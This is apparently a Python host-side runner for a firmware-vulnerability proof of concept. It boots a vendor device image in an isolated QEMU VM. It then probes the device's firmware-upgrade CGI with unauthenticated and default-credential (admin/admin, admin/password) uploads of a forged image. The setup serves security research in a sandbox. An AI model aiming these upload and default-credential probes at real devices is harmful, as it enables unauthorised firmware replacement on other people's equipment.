#!/usr/bin/env python3
"""B06-04 full-system emulation PoC runner (host side).

Boots ONE qemu-system-arm VM: Debian armmp kernel + the vendor rootfs as initramfs (built by
build_initramfs.sh), QEMU virt, TCG, user-mode networking restricted to one 127.0.0.1 port forward.
The guest runs the vendor system unmodified and executes poc/lab/poc.sh (vendor `fwupgrade` with the
forged images). The host additionally sends a few HTTP requests to the vendor mini_httpd through the
port forward (unauthenticated + default-credential probes of the upgrade CGI).

Usage: python3 -I emu_poc.py --initrd <root.cpio> --poc-img <poc_fw.img> --out <run dir> [--max-wait 300]
Stops the VM on "=== END" in the guest transcript (or timeout) and never leaves QEMU running.
"""
import argparse
import datetime
import json
import os
import shlex
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path

GUEST_IP = "192.168.1.245"
KDIR = Path.home() / "datasets/kernels/arm_virt"


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec="seconds")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--initrd", required=True)
    ap.add_argument("--poc-img", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--max-wait", type=int, default=200)
    ap.add_argument("--probes", default="on", choices=["on", "off"])
    a = ap.parse_args()
    out = Path(a.out)
    out.mkdir(parents=True, exist_ok=True)
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    q = ["qemu-system-arm", "-name", "B06-04-poc", "-no-user-config", "-nodefaults",
         "-M", "virt,highmem=off", "-cpu", "cortex-a15", "-accel", "tcg", "-smp", "1", "-m", "768M",
         "-no-reboot", "-display", "none", "-monitor", "none", "-pidfile", str(out / "qemu.pid"),
         "-kernel", str(KDIR / "vmlinuz-6.1.0-50-armmp"), "-initrd", str(Path(a.initrd).resolve()),
         "-append", "console=ttyAMA0,115200 earlycon=pl011,0x9000000 rdinit=/lab-init panic=-1 loglevel=7",
         "-serial", "file:" + str(out / "console.log"),
         "-netdev", "user,id=n0,restrict=on,ipv6=off,net=192.168.1.0/24,hostfwd=tcp:127.0.0.1:%d-%s:80" % (port, GUEST_IP),
         "-device", "virtio-net-device,netdev=n0,mac=52:54:00:06:04:01",
         "-device", "virtio-serial-device",
         "-chardev", "file,id=obs,path=" + str(out / "guest.log"),
         "-device", "virtserialport,chardev=obs,name=lab.stats"]
    (out / "qemu.cmd").write_text(shlex.join(q) + "\n")
    rec = dict(start=now(), host_port=port, guest=GUEST_IP, guest_port=80, requests=[], pid=None)
    guest = out / "guest.log"
    stop = {"v": False}

    def on_sig(*_):
        stop["v"] = True

    for sgn in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        signal.signal(sgn, on_sig)

    def rd(p):
        try:
            return p.read_bytes().replace(b"\0", b"")
        except OSError:
            return b""

    def gtext():
        return rd(guest)

    def probe(i, method, path, auth=None, form=None, label=""):
        url = "http://127.0.0.1:%d%s" % (port, path)
        cmd = ["curl", "-q", "--noproxy", "*", "-sS", "-i", "--raw", "--connect-timeout", "3", "--max-time", "6",
               "-H", "Host: " + GUEST_IP, "-X", method]
        if auth:
            cmd += ["-u", auth]
        if form:
            cmd += ["-F", form]
        cmd.append(url)
        res = subprocess.run(cmd, capture_output=True, timeout=10)
        (out / ("probe%d.http" % i)).write_bytes(res.stdout)
        (out / ("probe%d.stderr" % i)).write_bytes(res.stderr)
        first = res.stdout.split(b"\n")[0][:80].decode("latin1").strip()
        rec["requests"].append(dict(n=i, time=now(), label=label, method=method, path=path, auth=auth or "-",
                                    exit=res.returncode, bytes=len(res.stdout), status=first,
                                    error=res.stderr.decode("latin1").strip()[:200]))
        (out / "run.json").write_text(json.dumps(rec, indent=2) + "\n")
        with (out / "probes.txt").open("ab") as f:
            f.write(("=== %s ===\n# %s\n$ %s\n" % (now(), label, shlex.join(cmd).replace(str(Path.home()), "~"))).encode())
            f.write(res.stdout + res.stderr + b"\n[curl exit=%d]\n\n" % res.returncode)

    with (out / "qemu.log").open("wb") as log:
        p = subprocess.Popen(q, stdout=log, stderr=subprocess.STDOUT, stdin=subprocess.DEVNULL, start_new_session=True)
        rec["pid"] = p.pid
        (out / "run.json").write_text(json.dumps(rec, indent=2) + "\n")
        try:
            t0 = time.monotonic()
            ready = False
            while time.monotonic() - t0 < a.max_wait and not stop["v"]:
                if p.poll() is not None:
                    break
                txt = gtext()
                if not ready and b"\nREADY" in txt:
                    ready = True
                    rec["ready_after_s"] = round(time.monotonic() - t0, 1)
                    if a.probes == "on":
                        up = "/cgi-bin/upgradeFirmware.cgi"
                        form = "file=@%s;filename=poc_fw.img" % a.poc_img
                        probe(1, "GET", "/", label="GET / without credentials")
                        probe(2, "GET", "/firmware_upgrade_config.html", label="GET web upgrade page without credentials")
                        probe(3, "GET", "/does_not_exist.html", label="GET a non-existing file without credentials")
                        probe(4, "GET", up, label="GET the upgrade CGI without credentials")
                        probe(5, "POST", up, form=form, label="multipart POST of poc_fw.img to the upgrade CGI without credentials")
                        probe(6, "POST", up, auth="admin:admin", form=form, label="same POST, credentials admin/admin")
                        probe(7, "POST", up, auth="admin:password", form=form, label="same POST, credentials admin/password")
                        probe(8, "GET", "/upgradeFirmware.cgi", label="GET /upgradeFirmware.cgi (root, name mini_httpd special-cases) without credentials")
                        probe(9, "POST", "/upgradeFirmware.cgi", form=form, label="multipart POST to /upgradeFirmware.cgi without credentials")
                        probe(10, "GET", "/cgi-bin/", label="GET /cgi-bin/ directory without credentials")
                if b"=== END B06-04 guest PoC transcript ===" in txt or (
                        not ready and b"=== END B06-04 guest PoC transcript ===" in rd(out / "console.log")):
                    rec["end_after_s"] = round(time.monotonic() - t0, 1)
                    break
                time.sleep(1)
        finally:
            if p.poll() is None:
                rec["stopped_by_runner"] = True
                p.terminate()
                try:
                    p.wait(timeout=8)
                except subprocess.TimeoutExpired:
                    p.kill(); p.wait()
            rec.update(qemu_exit=p.returncode, end=now(), ready=ready)
            (out / "run.json").write_text(json.dumps(rec, indent=2) + "\n")
    print(json.dumps(rec, indent=2))
    return 0 if rec.get("end_after_s") else 2


if __name__ == "__main__":
    sys.exit(main())
